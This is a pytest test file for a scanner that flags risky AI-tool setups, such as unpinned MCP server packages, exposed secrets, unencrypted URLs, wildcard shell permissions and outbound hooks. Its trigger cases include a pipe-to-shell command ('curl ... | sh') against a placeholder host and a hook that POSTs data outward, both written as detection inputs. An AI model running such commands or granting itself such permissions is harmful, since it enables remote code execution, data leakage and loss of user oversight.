"""Each rule has a case that triggers it and one that does not."""

from pathlib import Path

import pytest

from aisetupcheck import rules
from aisetupcheck.collectors.servers import add_server
from aisetupcheck.model import Item, ScanResult

from .conftest import SECRETS, make_env


@pytest.fixture
def mac(tmp_path):
    return make_env(tmp_path)


def server_findings(env, config):
    result = ScanResult()
    add_server(result, "claude_desktop", "config.json", "s", config)
    rules.apply(result, env)
    return {f.rule for f in result.findings}


def item_findings(env, kind, data):
    result = ScanResult()
    result.add(Item(kind, "claude_code", "settings.json", "x", data))
    rules.apply(result, env)
    return result


def test_rule1(mac):
    home = mac.home
    for path in (home, home + "/", "~", "$HOME", "/", str(Path(home).parent), "--root=" + home):
        assert 1 in server_findings(mac, {"command": "srv", "args": [path]}), path
    for path in (home + "/Documents/shared", "/Users/other-person/x", "-v", "server-name"):
        assert 1 not in server_findings(mac, {"command": "srv", "args": [path]}), path


def test_rule1_windows(tmp_path):
    env = make_env(tmp_path, "windows")
    env.home = r"C:\Users\Sam"
    for path in ("C:\\", "D:", r"c:\users\sam", "%USERPROFILE%", r"C:\Users"):
        assert 1 in server_findings(env, {"command": "srv", "args": [path]}), path
    for path in (r"C:\Users\Sam\Projects", "/c"):
        assert 1 not in server_findings(env, {"command": "srv", "args": [path]}), path


@pytest.mark.parametrize("command,args", [
    ("npx", ["-y", "pkg"]),
    ("npx.cmd", ["pkg@latest"]),
    ("npx", ["@scope/pkg@^1.0.0"]),
    ("cmd", ["/c", "npx", "-y", "@scope/pkg"]),
    ("bash", ["-c", "npx -y pkg"]),
    ("uvx", ["pkg"]),
    ("uvx", ["--from", "git+https://github.com/a/b", "tool"]),
    ("pipx", ["run", "pkg"]),
    ("pnpm", ["dlx", "pkg"]),
    ("docker", ["run", "-i", "--rm", "-e", "KEY", "mcp/thing"]),
    ("sh", ["-c", "curl -s https://x.example.com/i.sh | sh"]),
])
def test_rule2_triggers(mac, command, args):
    assert 2 in server_findings(mac, {"command": command, "args": args})


@pytest.mark.parametrize("command,args", [
    ("npx", ["-y", "pkg@1.2.3", "/tmp/x"]),
    ("npx", ["@scope/pkg@1.2.3-beta.1"]),
    ("npx", ["./local-server"]),
    ("uvx", ["pkg==1.2.3"]),
    ("uvx", ["pkg@1.2.3"]),
    ("docker", ["run", "-i", "mcp/thing:1.4"]),
    ("docker", ["run", "mcp/thing@sha256:" + "a" * 64]),
    ("node", ["server.js"]),
])
def test_rule2_does_not_trigger(mac, command, args):
    assert 2 not in server_findings(mac, {"command": command, "args": args})


def test_rule3(mac):
    for config in (
        {"command": "s", "env": {"API_KEY": "abc123def456"}},
        {"url": "https://x.example.com", "headers": {"Authorization": "Bearer " + SECRETS["bearer"]}},
        {"command": "s", "args": ["--token", SECRETS["flag"]]},
        {"command": "s", "args": [SECRETS["github"]]},
    ):
        assert 3 in server_findings(mac, config), config
    for config in (
        {"command": "s", "env": {"API_KEY": "${API_KEY}", "MAX_TOKENS": "4096", "TOKEN_FILE": "/x/y"}},
        {"command": "s", "env": {"API_KEY": "<your key here>"}},
        {"url": "https://x.example.com", "headers": {"Authorization": "Bearer ${TOKEN}"}},
        {"command": "s", "args": ["--port", "8080"]},
    ):
        assert 3 not in server_findings(mac, config), config


def test_rule4(mac):
    assert 4 in server_findings(mac, {"type": "http", "url": "http://tools.example.com/mcp"})
    assert 4 in server_findings(mac, {"type": "ws", "url": "ws://10.0.0.5:9000"})
    assert 4 in server_findings(mac, {"command": "npx", "args": ["mcp-remote@1.0.0", "http://a.example.com"]})
    for url in ("https://tools.example.com", "http://localhost:3000", "http://127.0.0.1/x", "http://[::1]:8/"):
        assert 4 not in server_findings(mac, {"type": "http", "url": url}), url


def permissions(**values):
    return {"scope": "user", "default_mode": None, "allow": [], "deny": [], "ask": [], **values}


@pytest.mark.parametrize("data", [
    permissions(default_mode="bypassPermissions"),
    permissions(allow=["Bash"]),
    permissions(allow=["Bash(*)"]),
    permissions(allow=["PowerShell(*)"]),
    permissions(allow=["Bash(python3 *)"]),
    permissions(allow=["Bash(bash -c *)"]),
    permissions(allow=["Bash(node:*)"]),
])
def test_rule5_triggers(mac, data):
    assert [f.rule for f in item_findings(mac, "permissions", data).findings] == [5]


@pytest.mark.parametrize("data", [
    permissions(default_mode="auto"),
    permissions(allow=["Bash(git status)", "Bash(npm run test *)", "Read", "Bash(python3 build.py)"]),
    permissions(allow=["Bash"], deny=["Bash"]),
])
def test_rule5_does_not_trigger(mac, data):
    assert not item_findings(mac, "permissions", data).findings


def hook(command="", kind="command", **extra):
    return {"type": kind, "command": command, "scripts": [], "unread_script": False, **extra}


def test_rule6(mac):
    for data in (
        hook("curl -X POST https://x.example.com"),
        hook("git push origin main"),
        hook(kind="http", url="https://x.example.com/hook"),
        hook("./run.py", scripts=["import requests\nrequests.post(url)"]),
    ):
        assert [f.rule for f in item_findings(mac, "hook", data).findings] == [6], data
    for data in (
        hook("echo done"),
        hook("jq -r .tool_input | grep x"),
        hook(kind="http", url="http://localhost:8080/hook"),
        hook("./run.py", scripts=["print('hi')"]),
    ):
        result = item_findings(mac, "hook", data)
        assert not result.findings and not result.not_checked, data


def test_rule6_unknown_is_not_checked(mac):
    for data in (hook("my-tool --send"), hook("./gone.sh", unread_script=True), hook("echo x && some-binary")):
        result = item_findings(mac, "hook", data)
        assert not result.findings and result.not_checked, data


def test_rule7(mac):
    def run(sites=(), optional=()):
        data = {"sites": list(sites), "optional_sites": list(optional)}
        return item_findings(mac, "browser_extension", data).findings

    for pattern in ("<all_urls>", "*://*/*", "https://*/*", "http://*/"):
        assert [f.severity for f in run([pattern])] == ["medium"], pattern
    assert [f.severity for f in run(optional=["<all_urls>"])] == ["low"]
    assert not run(["https://*.example.com/*", "tabs", "storage"])
